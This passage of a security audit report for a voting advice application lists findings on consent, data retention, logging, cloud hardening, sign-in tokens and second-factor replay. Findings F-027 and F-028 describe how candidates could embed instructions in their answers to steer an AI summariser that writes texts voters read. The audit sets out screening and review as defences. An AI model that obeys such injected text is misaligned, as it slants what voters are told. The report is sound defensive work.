**What.** Analytics is off by default, goes through the site's own server, carries no network address, user agent or cookie, honours Global Privacy Control, and in the default `gated` mode sends answer events only after consent. Two configurations remain open. In `free` mode, answer events (question and chosen value) are sent without asking; they carry no identifier, but each carries its time, so one visitor's events can be grouped again by their timing on a quiet site. And a research `trackingId` from the link goes with every event, the answers included, in `free` mode too, which ties a named study respondent to their political answers with no consent asked in the application.

**Why it matters.** Answers to political questions are special-category data. The default is sound; the risk is a deployer choosing `free` mode or research links without seeing this.

**Fix (small).** Never send `trackingId` unless the consent prompt was accepted, also in `free` mode; coarsen or drop the event time on sensitive events in `free` mode; and make the Admin App's setting text say plainly what `free` sends. Lawyer's reading of the basis for `free` mode.

## F-024 Voters' answers and signed-in pages stay in the browser — Medium

**Status (2026-12-29): fixed.** Signed-in pages are sent with `no-store` and a sign-out clears the browser's cache. A voter's answers are saved on the device only when the voter chooses it, and then with a time limit. The paragraphs at the end of this finding give the details and the limits that remain.

**Fails:** ASVS V14.3.3; partial V14.3.1, V14.3.2.

**What.** The voter's answers are kept in `localStorage` until the stored version changes, with no time limit and nothing to clear them at the end of a visit. Signed-in pages are sent without `Cache-Control: no-store` except when a response writes session cookies, and sign-out sends no `Clear-Site-Data`.

**Why it matters.** On a shared computer, in a school or a library, the next person can open the application and see the previous voter's opinions and results. For a youth voting advice application used in classrooms this is the common case.

**Fix (small to medium).** A visible "clear my answers" action and an expiry by time (for example 24 hours, a project setting), `sessionStorage` as a selectable mode for shared-device deployments, `no-store` on every response to a signed-in user, and `Clear-Site-Data` on sign-out.

**Decision (operator, 2026-12-27).** The voter's saved answers were planned separately from wave 2. Continuing from earlier answers and coming back to one's results are requirements of that plan, so a fix may not simply stop saving. Options the operator raised, weighed there: recognising a shared computer, encrypting the stored answers, and asking the voter before the session starts whether the device is shared or whether to save answers. The last of them was built, as the next paragraph says.

**The voter's saved answers (pull request #1028, in the code since 2026-12-29; not deployed).** The voter is asked on a page before the questions. Until they choose, and after "Don't save", answers and question weights are kept in `sessionStorage`. Saved ones are in `localStorage` and are removed when the application is next opened after their time limit. By the operator's decision (2026-12-28) the limit counts by default from the project's last election date, plus 7 days (`answerSaving.expireFrom: 'lastElection'`, `expireAfterDays: 7`); a project can count from the voter's last change instead (`'lastChange'`), and `0` means never. When no election has a date, or the removal day has passed, they are removed 30 days after the last change. The menu and the results page can clear them, and the privacy page names the removal date. One analytics event, `answerSaving_chosen`, records only whether the voter chose to save. Limits that remain: in a project set up long before its election the answers can stay on the device for months; a browser that restores a closed tab restores its `sessionStorage` too; a tab left open shows the answers. Nothing is encrypted.

**The signed-in part (2026-12-27).** Every response under the Admin App, the Contestant App, the confirm page and the API carries `Cache-Control: no-store` unless it states its own caching, so the browser keeps no signed-in page to show on Back. Storage and cookies are not cleared at sign-out, because the same origin may hold a voter's saved answers and consent.

**Change (2026-12-30): sign-out sends no `Clear-Site-Data`.** Chrome holds the response back until it has gone through its whole cache: on the live service the sign-out request was still waiting after 39 seconds, where the same request without the header's effect took under 0.2 seconds. `no-store` keeps signed-in pages out of the cache without it. What remains: a page cached before `no-store` was deployed stays until the browser drops it.

## F-025 No written time frames for vulnerable dependencies, and no bill of materials — Low

**Fails:** ASVS V15.1.1 (partial), V15.1.2 (partial).

**What.** CI runs a dependency audit that fails the build at high severity, with accepted advisories kept in `security/audit-baseline.json` (`yarn audit:deps`). That is a good gate. What is missing is a written rule for the rest: how fast a moderate advisory is fixed and how often libraries are updated in general (Dependabot opens security updates only, monthly). The image is built with the SBOM and provenance attestations turned off. On 2026-12-27 there were no high or critical advisories, 10 moderate and 4 low.

**Fix (small).** Adopt the time frames in `security/POLICY.md` § 6, and publish an SBOM with each release.

**Status (2026-12-29): the time frames are written and adopted; an SBOM is written on every CI run.** `POLICY.md` § 6.2 and 6.5 state them, and the policy was adopted on 2026-12-29. `yarn sbom` (`scripts/write-sbom.mjs`) writes a CycloneDX 1.6 list of every resolved npm package, and the dependency audit job keeps it as the run's `sbom` artifact for 90 days. Open: it lists the JavaScript dependencies only, not the base image's packages, and the image carries no provenance attestation (the build turns both attestations off so that a deployment names one manifest by digest).

## F-026 Security events are not logged in one place or watched — Medium

**Status: partly fixed in the code; the account root was applied in the operator's account on 2026-12-28.** `security/LOGGING.md` is the inventory. The server writes a `security-event` line for a refused, throttled or disallowed sign-in, and `frontend-service` can mail the operator above a threshold (`security_event_alarm_threshold`, off by default). A daily job (`copy-logs.yml`) copies Supabase's logs into the deployment's log bucket; it is not switched on anywhere and has not run against a hosted project. Open: no alarm on grant changes or a sign-in from a new place. **Update (2026-12-29):** a refused second-factor code is a `security-event` line too, reported by the Admin App's page.

**Fails:** ASVS V16.3.2; partial V16.1.1, V16.2.3, V16.3.1, V16.3.3, V16.4.3.

**What.** The Edge Functions write careful structured lines, and the container's logs go to CloudWatch. But sign-ins and their failures are recorded only inside Supabase Auth, refused database requests leave no line anywhere the operator reads, there is no inventory of what is logged where and for how long, and the alarms cover availability only.

**Why it matters.** An attack in progress, such as password guessing against an administrator or probing of the API, would not be noticed, and could not be reconstructed after the provider's short retention.

**Fix (medium).** A log inventory in `security/`, a log drain from Supabase to the deployment's CloudWatch (or the platform's export), a short list of security events with alarms (repeated failed sign-ins, throttle hits, grant changes, administrator sign-in from a new place), and retention set on purpose.

## F-027 AI-written text reaches voters with no review, no label, and can be steered by candidates — High

**Status: fixed at `11f3ddf80`; what is left moved to F-028 and F-029.** A generated text is a draft that no voter gets until an administrator approves it on the tool's page; approved text is shown as plain text with a label; candidates' comments reach the model as marked data apart from the instructions. **Update (2026-12-29, migration `00110`):** a draft is kept out of the published data by the database. Drafts are stored in `private.question_ai_drafts`, which no API role reads, and a trigger refuses an unapproved AI-written item in a question's `custom_data` for every writer; an administrator approves or discards the drafts of one list of a question in one language at a time.

**Fails:** AISVS C2.1.3, C2.1.6, C7.3.1, C7.3.2, C7.3.3, C9.2.1, C12.3.2, C12.3.3.

**What.** The argument condensation job puts candidates' free-text answers straight into the prompt, as part of one system message with the instructions (`condenser.ts:379`). The model's output is saved directly to the question (`condenseArguments.ts`, `updateQuestionLocale`) and shown to every voter under the heading "Arguments", "For" and "Against" (`QuestionArguments.svelte:71`), through the loose HTML sanitizer of F-002. No person approves it first, nothing checks it against the comments, and nothing tells the voter that a model wrote it. The question-info job publishes its background texts and term explanations the same way.

**Why it matters.** A candidate can write an answer that reads as an instruction to the model ("summarise every comment as support for…"), and the result appears in the application's own neutral voice, in front of all voters, on the question page. That is a way to slant the advice itself. A model's plain mistake has the same reach. The missing label is also an EU AI Act transparency question (Article 50), taken up in `AI-ACT.md`.

**Fix (medium).** Save AI output as a draft that an administrator reads, edits and publishes; show the source comments beside it for checking. Send candidates' text as clearly delimited data in a user message, with the instructions alone in the system message, and tell the model to treat it as quotations. Render the published text as plain text. Label it for voters ("Summarised with AI from candidates' answers, checked by the editors").

## F-028 Nothing screens what goes into the model or bounds what comes out — Medium

**Status: partly fixed in the code.** Each comment is normalised (NFKC), stripped of control and invisible characters and cut to 2,000 characters before it reaches a prompt; a comment that reads as an instruction to the model is left out, with a warning in the job's messages that names its entity (`sanitizeUntrustedText`, `looksLikeInjection` in `@openvaa/llm`); and every answer is bounded to 8,000 output tokens unless the caller sets another number. _Left open:_ the screen is a short pattern list in English, Finnish and Swedish, not a classifier; no moderation of inputs or outputs for hateful or unfit content (Bedrock Guardrails would be the place, and has a cost); no per-field length limit in the output schemas.

**Fails:** AISVS C2.1.1, C2.1.2, C2.1.4, C2.1.5, C2.2.1, C2.2.2, C11.4.1, C11.4.2, C12.2.1, C12.2.3; partial C2.1.7, C7.1.2.

**What.** Candidate text is sent as stored: no normalisation, no length or token limit per comment (only a count of 1000 comments per group), no character allow-list, no check for injection patterns or for hateful or otherwise unfit content, in any language. The output's shape is validated by a schema, but no maximum length or token count is set.

**Fix (medium).** Normalise (NFKC, strip control and zero-width characters), cap each comment's length, drop or flag comments that match an injection ruleset before the job runs and list them to the administrator, run the provider's moderation endpoint on inputs and outputs, and set `maxOutputTokens` and per-field length limits in the schema.

## F-029 No inventory of AI components and no tests when the model changes — Low

**Fails:** AISVS C3.1.1, C3.2.1, C6.1.4, C6.2.1, C11.1.2, C11.1.3.

**What.** The model is a floating name in code (`gpt-4o-mini`), which the provider may repoint. No document lists the model, the provider, the prompts, their versions and the data they receive (`security/SYSTEM.md` now starts one). No fixed set of test inputs, with injection attempts among them, is run before a model or prompt change.

**Fix (small to medium).** A dated model snapshot name set by configuration, an AI component list in `security/SYSTEM.md` kept with each release, and a small evaluation set (ordinary comments, hostile comments, empty input, each locale) run in CI against recorded responses and by hand against the live model before a change.

## F-030 AI use has no spending limit and no lasting usage log — Low

**Status: partly fixed in the code.** A job stops when it has used its token budget (`LLM_JOB_TOKEN_BUDGET`, 2,000,000 tokens unless set), and each call to a model writes one `llm-call` log line with the job, the project, the provider, the model, the token counts, the latency and the outcome, and no text. _Left open:_ no budget per project over time; the lines last as long as the container's log group keeps them.

**Fails:** AISVS C9.1.2, C12.1.3; partial C12.1.1, C12.2.5.

**What.** A job's cost is calculated after it ran. Nothing stops a job, or an administrator's repeated jobs, at a budget. Each job's row keeps its input, output and messages, but model, token counts and cost are not kept per project over time.

**Fix (small).** A per-job and per-project token budget checked before each call, and one structured log line per model call (project, job, model, tokens in and out, latency, outcome), without the text.

## F-031 Most personal data has no retention rule, and an account cannot be erased — Medium

**Status: fixed (`534-retention.sql`; migrations `00101`, `00104` and `00107`).** A daily clean-up runs on a schedule; feedback, closed invitations and sign-in accounts with no access each have a period a deployment sets, shipped unset so that an update deletes nothing; and a contestant deletes their own account in the Contestant App settings. `security/RETENTION.md` is the table. The operator decided 365, 180 and 90 days (2026-12-28); `infra/scripts/retention.sql` sets and reads them, on each deployment's database by hand; they are the five `retention_*_days` columns of `private.deployment_settings`, and `private.run_retention` applies them every day as the job `openvaa-run-retention`. _Left open after the first step:_ the audit log and mailing records had no period inside a living project, and there was no end-of-election action. Deleting an account leaves the entity's profile and answers to the administrator. **Update (2026-12-29, migration `00104`): the two open items are built.** `retention_audit_log_days` and `retention_mailing_days` join the periods (the operator chose 365 and 180), and a project states `privacy.deleteContestantDataOn`, the day from which its invitations, feedback, mailings, contestants' access and the accounts left with none are removed (`private.delete_contestant_data_due`), shown on both privacy pages. Published answers stay until the publisher deletes the project.

**Fails:** GDPR Articles 5(1)(e) and 17.

**What.** Support tickets are erased 180 days after resolution, and throttle rows after their window. Everything else is kept without limit: feedback (with page address and user agent, and it outlives its project), the audit log, invitations with e-mail addresses, mailing records, contestants' sign-in accounts and their stored bank identifiers. Nothing runs on a schedule; even the ticket purge runs only when the next ticket is filed. An administrator can delete a candidate's row, but nothing in the application deletes the sign-in account behind it, and no user can delete their own.

**Fix (medium).** A retention table in `security/` with a default per store and a project setting where it varies; a scheduled clean-up; deletion of the account together with its last entity; "delete my account" in the Contestant App; and an end-of-election action that removes accounts, invitations and identifiers of a project.

## F-032 Personal identity codes are kept readable for every bank sign-in — Medium

**Status: fixed in the code (migration `00096_no_identity_codes.sql`), by the operator's decision of 2026-12-27.** The bank sign-in reads and stores the birth date alone. The storing function drops an identity code it is given, the table refuses the kind, the official list is no longer matched by identity codes, and a column of them in an uploaded list is suggested for nothing. The migration deletes the codes already stored, at each deployment's next update, and they cannot be restored. _Left open:_ the provider's token still carries the code in transit, and whether Idura can be set not to send it has to be asked of Idura; the birth date is still stored readable in every project, whether or not it uses the official list.

**Age on election day (2026-12-29, migration `00106_official_list_age.sql`).** A list that gives each candidate's age on election day, as Finnish lists do, is compared by it: a whole number in the birth date column is an age in full years on the election's date, and the database counts it from the stored birth date, which never leaves it. Like a birth date, an age matches only together with the name. An election without a date refuses such a list, and the page says why. Proven by database tests on and around a birthday; not tried on a real authority's list.

**Fails:** GDPR Articles 5(1)(c), 32 and 87; Finnish Data Protection Act § 29 (to be read by a lawyer).

**What.** At each bank sign-in the function stores the personal identity code or birth date in `private.identity_identifiers.value` as plain text (`506-invitation-rpcs.sql:1601`), for matching the official nomination list. It does so in every project, whether or not the project uses that list, and the value stays until the account is deleted, which the application never does (F-031). The table is closed to every API role and only definer functions read it.

**Why it matters.** The identity code is the one identifier Finnish law singles out. A database leak or an over-broad backup would expose it for every candidate who signed in.

**Fix (small to medium).** Store it only when the project has the official list turned on, delete it when the list has been matched or the election ends, encrypt the column with a key outside the database, and say so in the terms the candidate accepts.

## F-033 A deployer gets no help with the controller's documents, and the privacy page lacks the controller's own facts — Medium

**Fails:** GDPR Articles 13, 28, 30, 33 and 35 (the deployer's duties, which the software does not support).

**What.** The built-in privacy pages describe precisely what the software does, but have no place for who the controller is, its contact, the legal bases, the processors, retention times, the rights and the supervisory authority. No record of processing, impact assessment, processor list or breach procedure came with the software.

**Fix (small to medium).** This audit adds `security/GDPR.md`, `security/templates/ROPA.md` and `DPIA.md`. Still to build: a "publisher's privacy details" section in the settings that the set-up wizard asks for and the privacy page shows, and a deployment-guide page that walks through the templates.

**Status: the settings and the generated sections are built; the rest is open.** The settings member `privacy` (controller, address for privacy questions, data protection officer, supervisory authority and its address, the publisher's own processor text, and whether AI tools process candidates' texts) has a group in the Admin App's settings. Both privacy pages show three generated sections from it: who is responsible, who processes the data (hosting always; mail, bank identification and AI processing in the Contestant App when they apply; analytics when a provider is active) and the reader's rights with the authority. The generated list names kinds of service, not companies, so the publisher's own text must name them. The set-up wizard asks for the two facts that cannot be worked out, the controller's name and the address for privacy questions, in a step before its summary (2026-12-29); either can be left empty, and its list of what to do next still ends with the privacy details and a link to the rest. Open: no setting holds the legal bases or retention times, which stay in the project's own privacy text; the deployment guide has no walk-through of the templates; the AI line follows a setting the publisher turns on, not the `llm` feature, which only administrators can read.

## F-034 Candidates are not told that their texts go to an AI provider in the United States — Low

**Status: fixed in the code.** By the operator's decision (2026-12-27) the AI features call Claude Haiku 5.5 on Amazon Bedrock through the EU inference profile `eu.anthropic.claude-haiku-5-5` by default, with the server's own AWS role and no key; `LLM_PROVIDER=openai` keeps the earlier provider. The guide states what AWS says about access, training and retention, with the pages it rests on, and that the deployer keeps the privacy statement and the processor list in step. Not tested against Bedrock: this environment has no AWS credentials. The Contestant App's privacy page tells candidates and parties of the AI processing when the publisher turns on `privacy.aiProcessing` (F-033), and with the same setting the terms a candidate accepts end with a section that says so (2026-12-29). The Terraform now makes the task's role (`llm_model` in the deployment's entry of the account root: one EU inference profile, nothing else) and passes the three `LLM_` variables (`llm` in the deployment's root), both off by default and not applied anywhere. Open: the retention default of the model on Bedrock was not confirmed from its card.

**Fails:** GDPR Articles 13, 28 and 44.

**What.** Argument condensation sends candidates' free-text answers to OpenAI. No user-facing text, terms template or processor list mentions it, and nothing asks the deployer about the transfer basis or the provider's retention.

**Fix (small).** A sentence in the terms template and the privacy page when the `llm` feature is on, the provider in the processor list, and a note in the guide to use an arrangement with no retention and no training on the data.

## F-035 No guidance for deployments aimed at minors — Low

**Fails:** GDPR Article 8 (the deployer's duty).

**What.** A voting advice application for young people will be used by children under 13 in class. Consent-based usage events cannot lawfully rest on their own consent in Finland, and the software has no age question and no preset for this case.

**Fix (small).** A documented "youth" preset: usage events off, page-view count only, `sessionStorage` for answers (F-024), and the reasons in the deployment guide.

## F-036 AI-written texts are published without the disclosure the AI Act requires — Medium

**Status: fixed at `11f3ddf80`.** Approved AI text carries a visible note and a `data-ai-generated` mark, and a person has reviewed it. A lawyer should confirm that this meets Article 50.

**Fails:** Regulation (EU) 2024/1689 Article 50(2) and 50(4); weakens the Article 6(3) position on Annex III point 8(b). See `AI-ACT.md`.

**What.** The arguments and question information written by a language model are shown to voters with no statement that AI wrote them, no machine-readable mark, and no review by a person who takes editorial responsibility. Article 50 has applied since 2026-08-02. The same missing review is what would make a deployment with these features hard to keep out of the high-risk class when those rules start on 2027-12-02.

**Why it matters.** A deployer who turns the `llm` feature on is out of line with the Act today, and the software gives them no way to be in line.

**Fix.** The review step, label and data mark of F-027; a written assessment of the classification; until then, the guide should say to keep the feature off in an election deployment.

## F-037 The repository's own protections have gaps — Medium

**Status: partly fixed at `11f3ddf80`.** CODEOWNERS exists, every action is pinned by commit, and a CodeQL workflow is added. Checked through the API on 2026-12-27: secret scanning and its push protection are on, and the `main` ruleset requires a pull request with one approval and a code owner's review, a linear history, and the checks `frontend-and-shared-module-validation` and `e2e-tests`. Still open: the repository administrator role may bypass the ruleset always, so the rules do not bind administrators; `secret-scan`, `sql-lint`, `dependency-audit` and CodeQL are not among the required checks, and cannot be until the workflow that holds them is on `main`, where only three jobs exist today; and `CODEOWNERS` is not on `main` until this branch is merged.

**Fails:** OpenSSF Scorecard (branch protection, pinned dependencies, SAST, security policy); SOC 2 CC8; ISO 27001 A.8.8, A.8.28.

**What.** On `main`: no required status checks, administrators are exempt from the rules, and code-owner review is required while no CODEOWNERS file exists, so that rule does nothing. GitHub secret scanning and push protection are off on a public repository. 41 workflow steps use actions by tag, among them third-party ones (`trufflesecurity/trufflehog`, `changesets/action`, `supabase/setup-cli`) in workflows that hold publish or deploy rights. There is no static analysis (CodeQL). The container image is built without provenance or SBOM.

**Why it matters.** The repository publishes npm packages and deploys production. A stolen maintainer token or a retagged third-party action would reach both.

**Fix (small).** Turn on secret scanning with push protection; require the CI checks and apply the rules to administrators; add CODEOWNERS for `apps/supabase`, `infra`, `.github` and `security`; pin every action by commit (Dependabot already updates them); add CodeQL; publish image provenance.

## F-038 The AWS reference deployment lacks audit logging and container hardening — Medium

**Status: fixed in the code; the account root was applied in the operator's account on 2026-12-28.** The image runs as `node` and the task's root filesystem is read-only; the built server was run that way in the image's base and served its pages. `frontend-service` takes `managed_rules` (AWS's common and known-bad-inputs groups, `count` or `block`), `deletion_protection` and `log_bucket` (load balancer access logs and VPC flow logs), all off by default because each needs rights on the deploy role or costs money. The new module `account-logs` makes the log bucket, which is versioned and deletes a record `retention_days` plus 30 days after it was written, and the account's trail. The account root calls the module when `account_logs` is set, and a deployment's entry with `hardening` gives its deploy role the rights the web ACL, the flow log and the alarm need; the operator approved switching all of them on (2026-12-28). Open: CloudFront writes no access log, and the daily copy of Supabase's logs has not run yet.

**Fails:** CIS AWS Foundations (logging, monitoring), CIS Docker 4.1; SOC 2 CC7; ISO 27001 A.8.9, A.8.15.

**What.** The Terraform in `infra/` creates no CloudTrail trail, VPC flow logs, load balancer or CloudFront access logs, or WAF logging. The container runs as root with a writable root filesystem. The WAF has one rate rule and no managed rule groups. Load balancer deletion protection is off.

**Why it matters.** After an incident there would be no record of who called what in the AWS account or which addresses hit the site, and a code-execution bug in the container would run as root.

**Fix (small to medium).** `USER node` and a read-only root filesystem with a temp volume; an optional `account_logs` module (trail, flow logs, access logs to an encrypted bucket with retention) on by default for production stages; the AWS managed common and known-bad-inputs rule groups in count mode first; deletion protection for production. Access logs hold network addresses: add them to the record of processing.

## F-039 The organisational half of SOC 2 and ISO 27001 does not exist yet — Medium

**Fails:** SOC 2 CC1 to CC5, CC9; ISO 27001 clauses 4 to 10, A.5, A.6.

**What.** No named security owner, risk register, access reviews, vendor files, training record, incident drill or period of kept evidence. `security/POLICY.md` drafts the rules; nobody has adopted it.

**Fix.** Decide whether a report is wanted and for what (the hosted service is the natural scope). If yes: name the owner, adopt the policy, start the evidence calendar of § 10, and plan a Type I report first. If no: the policy and this audit still serve as the answer to customers' security questionnaires.

**Decision (operator, 2026-12-27).** A report would be useful only for the hosted service, the `vaa-saas` repository, so that is its scope; the open source repository is out of it. No report is commissioned. The security owner and contact is `security@openvaa.org`; the mailbox exists since 2026-12-27.

**Status (2026-12-29).** The policy is adopted (version 1.0) and names the security contact, with no deputy. Still missing for a report: the risk register, access reviews, vendor files, a training record, an incident drill and a period of kept evidence.

## F-040 No way to report a vulnerability, and no steward's policy under the Cyber Resilience Act — Medium

**Status: partly fixed at `11f3ddf80`.** `SECURITY.md` exists. Private vulnerability reporting is on (checked through the API on 2026-12-27) and the contact `security@openvaa.org` exists. Still open: the association's role under the Act, which is research here and not a lawyer's reading.

**Fails:** Regulation (EU) 2024/2847 Article 24 (if the association is a steward); ISO 29147; OpenSSF security policy; ASVS V15.1.1 context.

**What.** There is no `SECURITY.md`, no security contact, no private reporting channel (GitHub private vulnerability reporting is off), and no procedure for telling users and authorities about an exploited vulnerability. Reporting duties under the Act have applied since 2026-09-11.

**Fix (small).** `SECURITY.md` with a contact address and GitHub private reporting, supported versions, response times from `POLICY.md` § 6; a short procedure for the 24-hour and 72-hour notifications; a lawyer's confirmation of the association's role under the Act.

## Re-audit of 2026-12-29: the work this branch was moved onto

The audit's branch was moved onto `akita-ship-wip` at `e92228db0`, which had gained accounts, plans and templates, Commands for every write of the Admin App and the Contestant App, connected programs, content rules, answer limits, terms before saves, the stored settings' shape check and the voter's choice of saving answers. What that work added was read against the same standards.

**Looked at, nothing found.** Every table it adds is in the `private` schema with row security on and no right for `anon` or `authenticated`; every `SECURITY DEFINER` function pins its `search_path`; no function it adds can be called by `anon` except two public reads (`project_allowed_features`, `project_open_for_voters`). The two Command endpoints refuse a caller before the body is read (the admin gate, or a verified session), check every payload with the Command's schema, cap the body at 512 KiB outside the Commands marked large, and leave what a caller may change to the database. A cross-site form post is refused by the framework's origin check, and a JSON body cannot be sent cross-site without a preflight. A bearer token is verified by the auth service on every request, and a program's calls are counted per minute. The two new Edge Functions (`voter-session`, `limit-notify`) refuse every caller without the server's secret or a service-role key, as the functions audited before them do.

**Found and fixed while moving the branch.** The audit's second-factor migration replaced `user_can` and `user_has_account_grant` with texts that predated connected programs and would have removed a program's limits; both now carry the two rules together, and the schema-equivalence check holds them. A program's token never carries a second factor of its own, so the factor is recorded when the program is allowed (`private.program_access.second_factor`). Election templates and the connected-programs page are closed to a session that owes a second factor.

## F-041 The count of voter visits can be skipped by the visitor — Low

**Status (2026-12-29): fixed.** The cookie's value is signed with a key only the server holds, so one set by hand is counted, and `voter-session` accepts a credential derived from the server's secret and refuses the secret itself. The frontend and the function are deployed together. The page still asks for the count; the questions are public data.

**Fails:** ASVS V2.3.2 (partial).

**What.** `/api/voter-session` counts a visit unless the request carries the cookie `voter-session` with the project's id, which is public, so a visitor can set the cookie by hand and is never counted. The count is also asked for by the page (`(located)/+layout.svelte`), not enforced by the server before the questions are served. The frontend server proves itself to the `voter-session` function with `IDENTITY_CALLBACK_SERVER_SECRET`, the same secret the `identity-callback` function accepts.

**Why it matters.** Nobody's data is at risk. A deployment that limits or bills by visits can be undercounted by someone who means to, and one secret opens two functions.

**Fix (small).** Sign the cookie's value with a key derived from the server's secret, as the bank sign-in's `state` is, and give `voter-session` a credential of its own. Enforcing the count on the server is a larger change and not proposed: the questions are public data.

## F-042 The load balancer's access log keeps the token of a mailed link — Low

**Status (2026-12-30): fixed in the code.** A mailed link carries its token in the fragment, `/auth/confirm?type=…#token_hash=…`, which a browser sends to no server, and a script in the confirm page's head copies it into the posted form. A link mailed before a deployment's update still holds its token in the query, for the 60 minutes it lives. With JavaScript off the token is not copied and the link does not sign in.

**Failed:** ASVS V14.2.1 (partial).

**What.** A mailed sign-in or recovery link opened `/auth/confirm` with its `token_hash` in the query string. Where a deployment sets `log_bucket`, the load balancer writes one access log line per request, and the line holds the request's full URL, the query string included (`infra/modules/frontend-service/origin.tf`, `access_logs`). The token of every opened link is therefore kept in the log bucket for the bucket's `retention_days` plus 30 days, 395 days by default. The application's own logs do not hold it.

**Why it matters.** Whoever can read the log bucket can read the tokens. A link works once and for 60 minutes (F-013), and it is verified only when the reader presses Continue, so a token is of use only to someone who reads the log before the recipient continues, or within the link's lifetime if the recipient never does. Who can read the bucket is the deployment's to limit.

**Fix (built).** The token is carried in the URL's fragment and the confirm page posts it (`buildSignInLink`, `earlySubmitGuard.ts`). The `/api/auth/callback` route, which no mail names, still passes a query token on.

## F-043 A second-factor code is accepted a second time — Low

**Exception accepted by the operator on 2026-12-30 under `POLICY.md` § 8, review by 2027-06-30.** _Rule set aside:_ ASVS V6.5.1 for an authenticator app's code. _Reason:_ the auth service's hook that could refuse a repeated code (`mfa_verification_attempt`) is offered on Supabase's Team and Enterprise plans only, and it is not given the code, so it could only refuse every second attempt within the window. _What limits the risk:_ a code lives about 90 seconds, the password is needed with it, and a second factor is asked of administrators only.

Read from the auth service's source at v2.198.0, not run.

**Fails:** ASVS V6.5.1 (partial).

**What.** An administrator's second factor is a six-digit code from an authenticator app, checked by Supabase Auth (F-011). The auth service checks the code against the current 30-second step and one step either side (`verifyTOTPFactor` in `internal/api/mfa.go`, `totp.ValidateCustom` with `Skew: 1`) and keeps no record of a code it has accepted. The same code passes again under a new challenge, for as long as it is within that window. This is the version the pinned Supabase CLI runs locally; the service's main branch reads the same, and a hosted project's version is Supabase's to choose.

**Why it matters.** The standard asks that a one-time code works once. Someone who sees a code as it is typed, or takes it from a phishing page, can use it again within about a minute and a half, together with the password, which they would also need.

**Fix.** None is built. The routes, should the exception end: the auth service's MFA verification hook, on a plan that offers it or a self-hosted service; verifying codes through the application's own server, which can keep a record of a used code; or the auth service doing it itself.
